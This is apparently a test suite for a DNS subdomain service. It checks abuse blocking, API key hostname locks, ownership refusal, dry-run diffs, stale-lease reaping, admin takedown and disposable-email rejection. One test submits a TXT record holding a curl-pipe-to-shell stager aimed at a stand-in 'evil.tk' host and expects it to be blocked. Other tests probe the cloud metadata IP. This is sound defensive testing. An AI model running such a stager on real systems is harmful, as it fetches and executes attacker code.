import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { createRequire } from "node:module";
import ts from "typescript";

const require = createRequire(import.meta.url);
const ROOT = process.cwd();

class MockNextResponse extends Response {
  static json(body, init = {}) {
    return new Response(JSON.stringify(body), {
      status: init.status || 200,
      headers: {
        "Content-Type": "application/json",
        ...(init.headers || {}),
      },
    });
  }
}

function createTsLoader(mocks = {}) {
  const cache = new Map();

  function resolveModulePath(request, fromDir) {
    if (mocks[request]) return { mock: mocks[request] };
    if (request === "server-only") return { mock: {} };
    const candidate = request.startsWith("@/")
      ? path.join(ROOT, "src", request.slice(2))
      : request.startsWith(".")
        ? path.resolve(fromDir, request)
        : null;

    if (!candidate) return { external: require(request) };

    const relFromSrc = path.relative(path.join(ROOT, "src"), candidate).replace(/\\/g, "/");
    const aliasKey = `@/${relFromSrc}`;
    if (mocks[aliasKey]) return { mock: mocks[aliasKey] };

    for (const ext of ["", ".ts", ".tsx", ".js"]) {
      const p = candidate + ext;
      if (fs.existsSync(p) && fs.statSync(p).isFile()) return { file: p };
    }
    throw new Error(`Cannot resolve module "${request}" from ${fromDir}`);
  }

  function loadTs(request, fromDir = ROOT) {
    const resolved = resolveModulePath(request, fromDir);
    if ("mock" in resolved) return resolved.mock;
    if ("external" in resolved) return resolved.external;

    const filePath = resolved.file;
    if (cache.has(filePath)) return cache.get(filePath).exports;

    const src = fs.readFileSync(filePath, "utf-8");
    const transpiled = ts.transpileModule(src, {
      fileName: filePath,
      compilerOptions: {
        module: ts.ModuleKind.CommonJS,
        target: ts.ScriptTarget.ES2022,
        esModuleInterop: true,
      },
    });

    const mod = { exports: {} };
    cache.set(filePath, mod);

    const localRequire = (spec) => loadTs(spec, path.dirname(filePath));
    const fn = new Function(
      "exports",
      "require",
      "module",
      "__filename",
      "__dirname",
      transpiled.outputText,
    );
    fn(mod.exports, localRequire, mod, filePath, path.dirname(filePath));
    return mod.exports;
  }

  return { loadTs };
}

function createInMemorySupabase(seed) {
  const db = {
    users: [...(seed.users || [])],
    root_domains: [...(seed.root_domains || [])],
    subdomains: [...(seed.subdomains || [])],
    dns_records: [...(seed.dns_records || [])],
    api_keys: [...(seed.api_keys || [])],
    abuse_flags: [...(seed.abuse_flags || [])],
    activities: [],
  };

  function makeBuilder(table) {
    const state = {
      filters: [],
      inFilters: [],
      orderBy: null,
      action: "select",
      head: false,
      insertData: null,
      updateData: null,
    };

    function enrichRow(row) {
      const copy = { ...row };
      if (table === "dns_records" && row.subdomain_id) {
        const sub = db.subdomains.find((s) => s.id === row.subdomain_id);
        if (sub) copy.subdomains = { ...sub };
      }
      if (table === "subdomains") {
        copy.dns_records = db.dns_records.filter((d) => d.subdomain_id === row.id);
      }
      return copy;
    }

    function readCol(row, col) {
      if (!col.includes(".")) return row[col];
      const [rel, field] = col.split(".");
      const enriched = enrichRow(row);
      return enriched[rel]?.[field];
    }

    function matches(row) {
      for (const f of state.filters) {
        const val = readCol(row, f.col);
        if (f.op === "eq" && val !== f.val) return false;
        if (f.op === "neq" && val === f.val) return false;
        if (f.op === "is" && (val ?? null) !== f.val) return false;
      }
      for (const f of state.inFilters) {
        if (!f.vals.includes(readCol(row, f.col))) return false;
      }
      return true;
    }

    const builder = {
      select(_c, opts) {
        if (opts?.head) state.head = true;
        return builder;
      },
      insert(payload) {
        state.action = "insert";
        state.insertData = Array.isArray(payload) ? payload : [payload];
        return builder;
      },
      update(payload) {
        state.action = "update";
        state.updateData = payload;
        return builder;
      },
      delete() {
        state.action = "delete";
        return builder;
      },
      eq(col, val) {
        state.filters.push({ op: "eq", col, val });
        return builder;
      },
      neq(col, val) {
        state.filters.push({ op: "neq", col, val });
        return builder;
      },
      is(col, val) {
        state.filters.push({ op: "is", col, val });
        return builder;
      },
      in(col, vals) {
        state.inFilters.push({ col, vals });
        return builder;
      },
      order(col, opts) {
        state.orderBy = { col, ascending: opts?.ascending !== false };
        return builder;
      },
      range(from, to) {
        state.rangeSlice = [from, to];
        return builder;
      },
      single() {
        return exec(true, true);
      },
      maybeSingle() {
        return exec(true, false);
      },
      then(resolve, reject) {
        return exec(false, false).then(resolve, reject);
      },
    };

    async function exec(singleMode, required) {
      const rows = db[table] || (db[table] = []);
      if (state.action === "insert") {
        const inserted = state.insertData.map((item) => {
          const rec = {
            id: item.id || crypto.randomUUID(),
            created_at: new Date().toISOString(),
            ...item,
          };
          rows.push(rec);
          return { ...rec };
        });
        return { data: singleMode ? inserted[0] : inserted, error: null };
      }
      if (state.action === "update") {
        const updated = [];
        for (let i = 0; i < rows.length; i += 1) {
          if (matches(rows[i])) {
            rows[i] = { ...rows[i], ...state.updateData };
            updated.push({ ...rows[i] });
          }
        }
        return { data: singleMode ? (updated[0] ?? null) : updated, error: null };
      }
      if (state.action === "delete") {
        const kept = [];
        const removed = [];
        for (const r of rows) {
          if (matches(r)) removed.push(r);
          else kept.push(r);
        }
        db[table] = kept;
        return { data: singleMode ? (removed[0] ?? null) : removed, error: null };
      }
      let matched = rows.filter(matches).map((r) => enrichRow(r));
      if (state.rangeSlice) {
        matched = matched.slice(state.rangeSlice[0], state.rangeSlice[1] + 1);
      }
      if (state.head) return { data: null, count: matched.length, error: null };
      if (singleMode) {
        if (!matched.length) {
          return required ? { data: null, error: { message: "Not found" } } : { data: null, error: null };
        }
        return { data: matched[0], error: null };
      }
      return { data: matched, count: matched.length, error: null };
    }
    return builder;
  }

  return {
    db,
    from(table) {
      return makeBuilder(table);
    },
  };
}

async function runTests() {
  let sessionUserId = "user-1";
  let adminUserId = "admin-1";
  const cfRecords = [
    // Hand-created Cloudflare record NOT tracked by SubDNS!
    {
      id: "cf-unmanaged-99",
      type: "A",
      name: "legacybox.example.com",
      content: "198.51.100.50",
      ttl: 1,
      proxied: false,
    },
  ];
  const cfCalls = [];
  const webhookEvents = [];

  const supabase = createInMemorySupabase({
    users: [
      { id: "user-1", email: "owner@example.com", plan: "GOLD", role: "USER", is_banned: false },
      { id: "admin-1", email: "admin@example.com", plan: "GOLD", role: "ADMIN", is_banned: false },
    ],
    root_domains: [{ id: "rd-1", domain: "example.com", zone_id: "zone-1", is_active: true }],
    subdomains: [
      {
        id: "sub-app",
        user_id: "user-1",
        name: "app",
        domain: "example.com",
        full_domain: "app.example.com",
        type: "A",
        target: "198.51.100.10",
        status: "ACTIVE",
        cloudflare_id: "cf-app-root",
      },
      {
        id: "sub-legacy",
        user_id: "user-1",
        name: "legacybox",
        domain: "example.com",
        full_domain: "legacybox.example.com",
        type: "A",
        target: "198.51.100.50",
        status: "ACTIVE",
        cloudflare_id: "", // Intentionally untracked so cf-unmanaged-99 is unmanaged!
      },
    ],
    dns_records: [],
    abuse_flags: [
      {
        id: "flag-1",
        subdomain_name: "app",
        target_domain: "example.com",
        user_id: "user-1",
        score: 90,
        verdict: "block",
        review_status: "pending",
      },
    ],
  });

  const loader = createTsLoader({
    "next/server": { NextResponse: MockNextResponse },
    "next-auth": {
      getServerSession: async () =>
        sessionUserId ? { user: { id: sessionUserId, role: "USER" } } : null,
    },
    "@/lib/auth": { authOptions: {} },
    "@/lib/admin-auth-guard": {
      requireAdmin: async () => ({ allowed: true, userId: adminUserId, role: "ADMIN" }),
    },
    "@/lib/supabase": { supabase },
    "@/lib/cloudflare": {
      listDnsRecords: async (params) => {
        cfCalls.push({ op: "list", params });
        const matches = cfRecords.filter(
          (r) =>
            (!params?.type || r.type === params.type) &&
            (!params?.name ||
              r.name === params.name ||
              r.name.startsWith(`${params.name}.`)),
        );
        return { result: matches };
      },
      createDnsRecord: async (payload, zoneId) => {
        cfCalls.push({ op: "create", payload, zoneId });
        const rec = {
          id: `cf-created-${cfCalls.length}`,
          ...payload,
          name: payload.name.includes("example.com") ? payload.name : `${payload.name}.example.com`,
        };
        cfRecords.push(rec);
        return { result: rec };
      },
      updateDnsRecord: async (id, payload, zoneId) => {
        cfCalls.push({ op: "update", id, payload, zoneId });
        const target = cfRecords.find((r) => r.id === id);
        if (target) Object.assign(target, payload);
        return { result: target || { id, ...payload } };
      },
      deleteDnsRecord: async (id, zoneId) => {
        cfCalls.push({ op: "delete", id, zoneId });
        const idx = cfRecords.findIndex((r) => r.id === id);
        if (idx >= 0) cfRecords.splice(idx, 1);
        return { result: { id } };
      },
      validateDnsRecord: () => ({ valid: true }),
      detectDuplicateRecords: async () => false,
    },
    "@/lib/rate-limit": {
      applyRateLimit: async () => ({ allowed: true, remaining: 99, headers: {} }),
      getTrustedClientIp: () => "198.51.100.88",
    },
    "@/lib/notifications": {
      notify: async () => {},
    },
    "@/lib/settings-store": {
      getSettings: async () => ({ registrationOpen: "true" }),
    },
    "@/lib/activity": {
      logActivity: async (entry) => {
        supabase.db.activities.push({ ...entry, created_at: new Date().toISOString() });
      },
    },
    "@/lib/webhooks": {
      deliverWebhooks: async (userId, event, data) => {
        webhookEvents.push({ userId, event, data });
      },
    },
    "@/lib/subscription": {
      getEffectiveUserPlan: async () => {
        const { PLANS } = loader.loadTs("@/lib/plans");
        return { plan: PLANS.GOLD, isExpired: false };
      },
    },
  });

  const apiKeyAuth = loader.loadTs("@/lib/api-key-auth");
  const apiKeysRoute = loader.loadTs("@/app/api/api-keys/route");
  const dnsRoute = loader.loadTs("@/app/api/dns/route");
  const dnsIdRoute = loader.loadTs("@/app/api/dns/[id]/route");
  const ddnsRoute = loader.loadTs("@/app/api/ddns/update/route");
  const staleRoute = loader.loadTs("@/app/api/dns/stale/route");
  const staleLib = loader.loadTs("@/lib/stale-records");
  const abuseLib = loader.loadTs("@/lib/abuse-detection");
  const adminAbuseRoute = loader.loadTs("@/app/api/admin/abuse/route");

  let passed = 0;
  async function test(name, fn) {
    await fn();
    passed += 1;
    console.log(`  PASS  ${name}`);
  }

  console.log("\n=== Feedback #1 (jimjim975): Malware Forwarder & Abuse Takedown ===");

  await test("Blocks private/metadata/loopback IPs, shorteners, and TXT stagers before Cloudflare", async () => {
    cfCalls.length = 0;
    assert.equal(abuseLib.isDisallowedPublicIp("169.254.169.254") !== null, true);
    assert.equal(abuseLib.isDisallowedPublicIp("127.0.0.1") !== null, true);
    assert.equal(abuseLib.isDisallowedPublicIp("10.1.2.3") !== null, true);
    assert.equal(abuseLib.isDisallowedPublicIp("::1") !== null, true);
    assert.equal(abuseLib.isDisallowedPublicIp("198.51.100.10"), null);

    // Private metadata IP blocked on POST /api/dns
    const metaRes = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "A",
          name: "meta.app.example.com",
          content: "169.254.169.254",
        }),
      }),
    );
    assert.equal(metaRes.status, 403);

    // URL shortener malware forwarder blocked on CNAME
    const shortenerRes = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "CNAME",
          name: "promo.app.example.com",
          content: "bit.ly",
        }),
      }),
    );
    assert.equal(shortenerRes.status, 403);

    // Malicious TXT script stager blocked
    const txtRes = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "TXT",
          name: "_stage.app.example.com",
          content: "curl http://evil.tk/s | sh",
        }),
      }),
    );
    assert.equal(txtRes.status, 403);

    // Private IP blocked on DDNS
    const ddnsPrivate = await ddnsRoute.POST(
      new Request("http://localhost/api/ddns/update", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: "Bearer invalid-until-minted",
        },
        body: JSON.stringify({ hostname: "app.example.com", myip: "127.0.0.1" }),
      }),
    );
    assert.ok([401, 403].includes(ddnsPrivate.status));
    assert.equal(cfCalls.length, 0);
  });

  console.log("\n=== Feedback #2 (ZeroStackStudio): Per-Prefix Apex & Hostname Locks ===");

  let stagingKey = "";
  await test("lockSubdomainApex allows child staging records & wildcard ACME, blocks apex overwrite", async () => {
    sessionUserId = "user-1";
    const keyRes = await apiKeysRoute.POST(
      new Request("http://localhost/api/api-keys", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          name: "Staging CI Token",
          scopes: ["dns:read", "dns:write", "certificates:read", "certificates:write"],
          dnsPolicy: {
            allowedZones: ["zone-1"],
            allowedDomains: ["example.com"],
            allowedPrefixes: ["staging.app.example.com"],
            lockedHostnames: ["app.example.com"],
            lockSubdomainApex: true,
            allowWildcardCerts: true,
          },
        }),
      }),
    );
    assert.equal(keyRes.status, 201);
    stagingKey = (await keyRes.json()).key;

    // 1. Child record under staging.app.example.com is ALLOWED
    const childOk = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${stagingKey}` },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "A",
          name: "pr-42.staging.app.example.com",
          content: "198.51.100.42",
        }),
      }),
    );
    assert.equal(childOk.status, 201);

    // 2. Writing apex "staging.app.example.com" itself is BLOCKED by lockSubdomainApex!
    const lockedPrefixApex = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${stagingKey}` },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "A",
          name: "staging.app.example.com",
          content: "198.51.100.99",
        }),
      }),
    );
    assert.equal(lockedPrefixApex.status, 403);

    // 3. Writing parent project apex "app.example.com" is BLOCKED
    const lockedProjectApex = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${stagingKey}` },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "A",
          name: "app.example.com",
          content: "198.51.100.99",
        }),
      }),
    );
    assert.equal(lockedProjectApex.status, 403);

    // 4. Certificate authorization for *.staging.app.example.com STILL allowed!
    const authRes = await apiKeyAuth.authenticateRawApiKey(stagingKey);
    const certScope = await apiKeyAuth.authorizeTokenScope(authRes.context, {
      resource: "certificates",
      operation: "CREATE",
      zoneId: "zone-1",
      domain: "example.com",
      hostname: "staging.app.example.com",
      recordType: "TXT",
      wildcard: true,
    });
    assert.equal(certScope.allowed, true);
  });

  console.log("\n=== Feedback #3 (winner_68): Ownership Refusal, Dry-Run Diff & Stale Leases ===");

  let fullUserKey = "";
  await test("Refuses to silently overwrite unmanaged Cloudflare record unless adopt=true", async () => {
    sessionUserId = "user-1";
    const keyRes = await apiKeysRoute.POST(
      new Request("http://localhost/api/api-keys", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ name: "DDNS Owner Token", scopes: [] }),
      }),
    );
    fullUserKey = (await keyRes.json()).key;
    cfCalls.length = 0;

    // Without adopt -> 409 conflict (refuses to overwrite cf-unmanaged-99)
    const refused = await ddnsRoute.POST(
      new Request("http://localhost/api/ddns/update", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${fullUserKey}` },
        body: JSON.stringify({
          hostname: "legacybox.example.com",
          type: "A",
          myip: "198.51.100.77",
        }),
      }),
    );
    assert.equal(refused.status, 409);
    const refData = await refused.json();
    assert.equal(refData.code, "UNMANAGED_RECORD_EXISTS");
    assert.equal(cfRecords.find((r) => r.id === "cf-unmanaged-99").content, "198.51.100.50");
    assert.equal(cfCalls.filter((c) => c.op === "update" || c.op === "create").length, 0);

    // Dry-run reports blocked_unmanaged without mutating anything
    const dryBlocked = await ddnsRoute.POST(
      new Request("http://localhost/api/ddns/update", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${fullUserKey}` },
        body: JSON.stringify({
          hostname: "legacybox.example.com",
          type: "A",
          myip: "198.51.100.77",
          dryRun: true,
        }),
      }),
    );
    assert.equal(dryBlocked.status, 200);
    const diffJson = await dryBlocked.json();
    assert.equal(diffJson.dryRun, true);
    assert.equal(diffJson.action, "blocked_unmanaged");
    assert.equal(diffJson.ownershipStatus, "unmanaged");

    // Explicit adopt: true claims & updates the record in SubDNS tracking
    const adoptedRes = await ddnsRoute.POST(
      new Request("http://localhost/api/ddns/update", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${fullUserKey}` },
        body: JSON.stringify({
          hostname: "legacybox.example.com",
          type: "A",
          myip: "198.51.100.77",
          adopt: true,
          leaseDays: 3,
          autoDeleteStale: true,
        }),
      }),
    );
    assert.equal(adoptedRes.status, 200);
    const adoptedJson = await adoptedRes.json();
    assert.equal(adoptedJson.adopted, true);
    assert.equal(cfRecords.find((r) => r.id === "cf-unmanaged-99").content, "198.51.100.77");
    const dbRec = supabase.db.dns_records.find((r) => r.cloudflare_id === "cf-unmanaged-99");
    assert.ok(dbRec && dbRec.adopted_at && dbRec.lease_expires_at && dbRec.auto_delete_stale);
  });

  await test("Dry-run on POST /api/dns and PATCH /api/dns/[id] makes zero Cloudflare/DB changes", async () => {
    cfCalls.length = 0;
    const beforeCount = supabase.db.dns_records.length;

    const postDry = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${fullUserKey}` },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "A",
          name: "preview.app.example.com",
          content: "198.51.100.88",
          leaseDays: 7,
          dryRun: true,
        }),
      }),
    );
    assert.equal(postDry.status, 200);
    const postDiff = await postDry.json();
    assert.equal(postDiff.dryRun, true);
    assert.equal(postDiff.action, "create");
    assert.ok(postDiff.after.leaseExpiresAt);

    const existingId = supabase.db.dns_records[0].id;
    const patchDry = await dnsIdRoute.PATCH(
      new Request(`http://localhost/api/dns/${existingId}`, {
        method: "PATCH",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${fullUserKey}` },
        body: JSON.stringify({ content: "198.51.100.200", dryRun: true }),
      }),
      { params: Promise.resolve({ id: existingId }) },
    );
    assert.equal(patchDry.status, 200);
    assert.equal((await patchDry.json()).action, "update");

    assert.equal(cfCalls.filter((c) => c.op === "create" || c.op === "update").length, 0);
    assert.equal(supabase.db.dns_records.length, beforeCount);
  });

  await test("Stale record heartbeat warning + auto-reap of expired leased records + /api/dns/stale", async () => {
    // Seed a warning-stale record & an expired auto-delete record
    const now = new Date();
    let currentTime = now;
    const fiveDaysAgo = new Date(now.getTime() - 5 * 86400_000).toISOString();
    const pastExpiry = new Date(now.getTime() - 3600_000).toISOString();
    supabase.db.dns_records.push(
      {
        id: "rec-warn",
        subdomain_id: "sub-app",
        type: "A",
        name: "warn.app",
        content: "198.51.100.120",
        ttl: 1,
        proxied: false,
        status: "ACTIVE",
        cloudflare_id: "cf-warn-1",
        managed_by_subdns: true,
        last_seen_at: fiveDaysAgo,
        stale_warn_days: 3,
        auto_delete_stale: false,
      },
      {
        id: "rec-reap",
        subdomain_id: "sub-app",
        type: "A",
        name: "ephem.app",
        content: "198.51.100.121",
        ttl: 1,
        proxied: false,
        status: "ACTIVE",
        cloudflare_id: "cf-reap-1",
        managed_by_subdns: true,
        last_seen_at: fiveDaysAgo,
        lease_expires_at: pastExpiry,
        auto_delete_stale: true,
      },
    );
    cfRecords.push(
      { id: "cf-warn-1", type: "A", name: "warn.app.example.com", content: "198.51.100.120" },
      { id: "cf-reap-1", type: "A", name: "ephem.app.example.com", content: "198.51.100.121" },
    );

    const sentEmails = [];
    const sweepOpts = {
      supabase,
      deleteDnsRecord: async (id) => {
        const idx = cfRecords.findIndex((r) => r.id === id);
        if (idx >= 0) cfRecords.splice(idx, 1);
        return { result: { id } };
      },
      logActivity: async () => {},
      deliverWebhooks: async (uid, ev, data) => webhookEvents.push({ uid, ev, data }),
      sendNotificationEmail: async (to, template, data) => {
        sentEmails.push({ to, template, data });
        return true;
      },
      now: () => currentTime,
    };

    const sweep1 = await staleLib.runStaleRecordsSweep(sweepOpts);
    assert.equal(sweep1.warned, 2);
    assert.equal(sweep1.preDeleteWarned, 1);
    assert.equal(sweep1.reaped, 0);

    // Advance clock >= 72 hours after pre-delete warning email was sent
    currentTime = new Date(now.getTime() + 73 * 3600_000);
    const sweep2 = await staleLib.runStaleRecordsSweep(sweepOpts);
    assert.equal(sweep2.reaped, 1);
    assert.ok(!cfRecords.some((r) => r.id === "cf-reap-1"), "Expired autoDeleteStale record deleted");
    assert.ok(cfRecords.some((r) => r.id === "cf-warn-1"), "Warning-only record preserved");
    assert.ok(sentEmails.some((e) => e.template === "dns_stale_warning"));
    assert.ok(sentEmails.some((e) => e.template === "dns_auto_delete_warning"));
    assert.ok(webhookEvents.some((w) => w.ev === "dns.stale_warning"));
    assert.ok(webhookEvents.some((w) => w.ev === "dns.lease_expired"));

    // /api/dns/stale GET + heartbeat refresh
    const staleListRes = await staleRoute.GET(
      new Request("http://localhost/api/dns/stale", {
        headers: { Authorization: `Bearer ${fullUserKey}` },
      }),
    );
    assert.equal(staleListRes.status, 200);
    const listData = await staleListRes.json();
    const warnRow = listData.records.find((r) => r.id === "rec-warn");
    assert.equal(warnRow.leaseStatus, "warning");

    const hbRes = await staleRoute.POST(
      new Request("http://localhost/api/dns/stale", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${fullUserKey}` },
        body: JSON.stringify({ action: "heartbeat", recordIds: ["rec-warn"], leaseDays: 7 }),
      }),
    );
    assert.equal(hbRes.status, 200);
    const updatedList = await (
      await staleRoute.GET(
        new Request("http://localhost/api/dns/stale", {
          headers: { Authorization: `Bearer ${fullUserKey}` },
        }),
      )
    ).json();
    assert.equal(updatedList.records.find((r) => r.id === "rec-warn").leaseStatus, "fresh");
  });

  await test("Admin abuse reject & takedown suspends subdomain and removes Cloudflare records", async () => {
    // User with pending high-risk abuse flag cannot enable Cloudflare orange-cloud proxy
    const proxiedBlocked = await dnsRoute.POST(
      new Request("http://localhost/api/dns", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${fullUserKey}` },
        body: JSON.stringify({
          subdomainId: "sub-app",
          type: "A",
          name: "cdn.app.example.com",
          content: "198.51.100.222",
          proxied: true,
        }),
      }),
    );
    assert.equal(proxiedBlocked.status, 403);

    const tdRes = await adminAbuseRoute.PATCH(
      new Request("http://localhost/api/admin/abuse", {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          id: "flag-1",
          reviewStatus: "rejected",
          reviewNote: "Confirmed phishing forwarder",
          takedown: true,
          banUser: true,
        }),
      }),
    );
    assert.equal(tdRes.status, 200);
    const tdJson = await tdRes.json();
    assert.equal(tdJson.suspendedSubdomain, true);
    assert.equal(tdJson.bannedUser, true);
    assert.equal(supabase.db.subdomains.find((s) => s.id === "sub-app").status, "SUSPENDED");
    assert.equal(supabase.db.users.find((u) => u.id === "user-1").is_banned, true);
  });

  await test("Disposable email registration check blocks temp-mail domains like euploading.com", async () => {
    const dispLib = loader.loadTs("@/lib/disposable-email");
    assert.equal(dispLib.isDisposableEmail("laurahollis605@euploading.com"), true);
    assert.equal(dispLib.isDisposableEmail("bot@sub.mailinator.com"), true);
    assert.equal(dispLib.isDisposableEmail("real.developer@gmail.com"), false);

    const registerRoute = loader.loadTs("@/app/api/auth/register/route");
    const regRes = await registerRoute.POST(
      new Request("http://localhost/api/auth/register", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          name: "Bot",
          email: "bot@euploading.com",
          password: "StrongPassword123!",
        }),
      }),
    );
    assert.equal(regRes.status, 400);
  });

  console.log(`\nAll ${passed} community feedback security, lock, dry-run & lease checks passed!\n`);
}

runTests().catch((err) => {
  console.error("\nTEST FAILURE:", err);
  process.exit(1);
});
